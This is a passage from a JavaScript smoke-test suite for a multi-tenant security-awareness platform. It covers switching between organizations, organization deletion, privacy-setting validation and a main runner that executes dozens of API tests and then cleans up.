  const switched = await api('/auth/switch-organization', { method: 'POST', body: JSON.stringify({ organizationId: orgBCreate.body.id }) }, platformAdmin.accessToken);
  assert((switched.status === 200 || switched.status === 201) && switched.body.user.tenantId === orgBCreate.body.id, `User A switches from Organization A to Organization B (got ${switched.status})`);

  assert(JSON.stringify((await api('/me/preferences', {}, switched.body.accessToken)).body) === JSON.stringify({ theme: 'DARK' }), 'User A personal preferences SURVIVE the organization switch unchanged (they belong to the user, not the org)');

  const renameOrgB = await api('/organizations/me', { method: 'PATCH', body: JSON.stringify({ name: `Renamed Critical Org ${stamp}` }) }, switched.body.accessToken);
  assert(renameOrgB.status === 200 && renameOrgB.body.name === `Renamed Critical Org ${stamp}`, 'User A renames Organization B while switched into it');

  const homeOrgAfter = (await api('/organizations/me', {}, platformAdmin.accessToken)).body;
  assert(homeOrgAfter.name === homeOrgBefore.name && homeOrgAfter.id === homeOrgId, "Organization A (User A's original session/org) is completely UNCHANGED by the Organization B rename");
  assert(JSON.stringify((await api('/me/preferences', {}, platformAdmin.accessToken)).body) === JSON.stringify({ theme: 'DARK' }), "switching back to Organization A: User A's personal preferences are STILL unchanged — never touched by any organization operation");

  // reset User A's preferences so this test is repeatable without accumulating drift
  await api('/me/preferences', { method: 'PUT', body: JSON.stringify({ theme: 'SYSTEM', language: 'fr', timezone: 'Europe/Paris' }) }, platformAdmin.accessToken);
}

async function testOrganizationDeletionWithCustomRole() {
  console.log('\n— an organisation with a custom role can be deleted —');
  const stamp = Date.now();
  const name = `Roles ${stamp}`;
  const owner = await signup('Owner Roles', name, `owner-roles-${stamp}@example.com`);
  const role = await api('/custom-roles', { method: 'POST', body: JSON.stringify({ name: 'Lecture', permissions: ['reports.view'] }) }, owner.accessToken);
  assert(role.status === 201 || role.status === 200, `a custom role is created (got ${role.status})`);
  const request = await api('/organizations/me/deletion-request', { method: 'POST', body: JSON.stringify({ confirmName: name, password: 'password123' }) }, owner.accessToken);
  assert(request.status === 201 || request.status === 200, `the owner asks for the deletion (got ${request.status})`);
  const admin = await adminLogin();
  const executed = await api(`/admin/organizations/deletion-requests/${owner.user.tenantId}/execute`, { method: 'POST' }, admin.accessToken);
  assert(executed.status === 201 || executed.status === 200, `the deletion succeeds with a custom role in the organisation (got ${executed.status})`);
}

async function testConfigurableObservationWindow(orgA) {
  console.log('\n— configurable observation window —');
  const before = (await api('/settings/privacy', {}, orgA.accessToken)).body;
  assert(before.observationDays === 7, `7 days by default (got ${before.observationDays})`);
  assert((await api('/settings/privacy', { method: 'PUT', body: JSON.stringify({ observationDays: 0 }) }, orgA.accessToken)).status === 400, 'less than one day is refused');
  assert((await api('/settings/privacy', { method: 'PUT', body: JSON.stringify({ observationDays: 91 }) }, orgA.accessToken)).status === 400, 'more than 90 days is refused');
  const saved = await api('/settings/privacy', { method: 'PUT', body: JSON.stringify({ observationDays: 14 }) }, orgA.accessToken);
  assert(saved.body.observationDays === 14 && saved.body.minGroupSize === before.minGroupSize, 'the setting is saved and leaves the others untouched');
  await api('/settings/privacy', { method: 'PUT', body: JSON.stringify({ observationDays: before.observationDays }) }, orgA.accessToken);
}

async function main() {
  console.log(`Running smoke tests against ${API_URL}`);
  try {
    // Only two signups for the whole suite (the auth signup route is rate-limited to 5/min) —
    // every test that needs two isolated tenants reuses these same two organizations.
    const stamp = Date.now();
    const orgA = await signup('Owner A', `Org A ${stamp}`, `owner-a-${stamp}@example.com`);
    const orgB = await signup('Owner B', `Org B ${stamp}`, `owner-b-${stamp}@example.com`);

    await testOnboardingCacheInvalidation(orgA);
    await testAdminConsoleSeparation(orgA);
    await testTenantIsolation(orgA, orgB);
    await testRbac();
    await testCampaignStateMachine(orgA);
    await testInactiveEmployeesNeverTargeted(orgA);
    await testDeletedEmployeeComesBack(orgA);
    await testGdprErasureIsComplete(orgA);
    await testEmployeeValidationAndEmailCorrection(orgA, orgB);
    await testDepartmentGroups(orgA, orgB);
    await testArchivedEmployees(orgA, orgB);
    await testEmployeeHistory(orgA, orgB);
    await testCsvGuardAndAuditDetails(orgA);
    await testConcurrentWrites(orgA);
    await testTemplateIsolationAndRbac(orgA, orgB);
    await testTemplateLifecycleAndCampaignIntegration(orgA);
    await testEmailTemplateIsolationSymmetry(orgA, orgB);
    // Runs before the SMTP tests below deliberately misconfigure org A's SMTP host — otherwise the
    // funnel campaign's email send would fail against that broken (unreachable) configuration.
    await testTrackingFunnelAndAnalytics(orgA, orgB);
    await testUserManagementAndPermissions(orgA, orgB);
    await testDashboardOrderingAndPermissionAwareDashboard(orgA);
    await testReportsOverviewAndPdfExport(orgA, orgB);
    await testReportArchive(orgA, orgB);
    await testAwarenessPrograms(orgA, orgB);
    await testTemplateCatalog(orgA, orgB);
    await testTemplateLanguageAndUsage(orgA, orgB);
    // Must run before the SMTP tests below deliberately misconfigure org A's SMTP host — otherwise
    // this test's own campaign-completion polling would never leave RUNNING/FAILED.
    await testNotifications(orgA, orgB);
    await testKnowledgeBase(orgA, orgB);
    await testHumanRisk(orgA, orgB);
    // Needs working e-mail delivery and a fresh org A dashboard cache, like the tests around it.
    await testTeachableMoment(orgA, orgB);
    await testCyberLeague(orgA, orgB);
    await testEmployeePortal(orgA, orgB);
    await testSentinel(orgA, orgB);
    await testPasswordHealth(orgA, orgB);
    await testGroupsWorkflow(orgA, orgB);
    await testOrganizationLogo(orgA, orgB);
    await testMyAvatar(orgA, orgB);
    await testMemberEmailAndAvatars(orgA, orgB);
    await testMemberInvitationsAndRemoval();
    await testPasswordReset();
    await testCampaignPasswordStrength(orgA, orgB);
    await testTemplateLibrary(orgA, orgB);
    await testImportedTemplates(orgA, orgB);
    await testEmailCssCompilationAndTemplateImmutability(orgA);
    await testVisualBlockEditor(orgA, orgB);
    await testVisualBlockEditorV2(orgA);
    await testTrainingLibrary(orgA, orgB);
    await testCourseListSorting(orgA);
    await testCourseStudio(orgA, orgB);
    await testCourseStudioImageUpload(orgA, orgB);
    await testCourseLearning(orgA, orgB);
    await testCourseAssignmentSystem(orgA, orgB);
    await testCourseConcurrency(orgA);
    await testCourseInviteEmail(orgA);
    await testPlatformCourses(orgA, orgB);
    await testEmployeeImportTemplate(orgA);
    await testBreachMonitoring(orgB);
    await testCampaignDeletion(orgA, orgB);
    await testTrainingPrograms(orgA, orgB);
    await testProductModuleLocks();
    await testPersonalVsOrganizationSettings(orgA, orgB);
    await testSmtpConfigIsolation(orgA, orgB);
    await testSmtpConnectionAndTestEmailErrors(orgA);
    await testMultiTenantSecurityMatrix(orgA, orgB);
    await testMultiOrganizationReseller(orgA, orgB);
    await testReportButton(orgA, orgB);
    await testMfa();
    await testTrackingTokenValidity();
    await testOrganizationDeletionWithCustomRole();
    await testConfigurableObservationWindow(orgA);
  } catch (error) {
    failed += 1;
    console.error('\nSmoke test crashed:', error);
  }

  // Housekeeping: never leave test rows in the shared library.
  try {
    const admin = await adminLogin();
    for (const id of createdGlobalPageTemplates) await api(`/admin/page-templates/${id}`, { method: 'DELETE' }, admin.accessToken);
    // Already deleted by the test itself when it ran to the end (404 then, harmless).
    for (const id of createdGlobalArticles) await api(`/admin/knowledge-base/${id}`, { method: 'DELETE' }, admin.accessToken);
  } catch {
    console.warn('  (cleanup of test page templates and articles skipped)');
  }

  console.log(`\n${passed} passed, ${failed} failed`);
  process.exit(failed > 0 ? 1 : 0);
}

main();
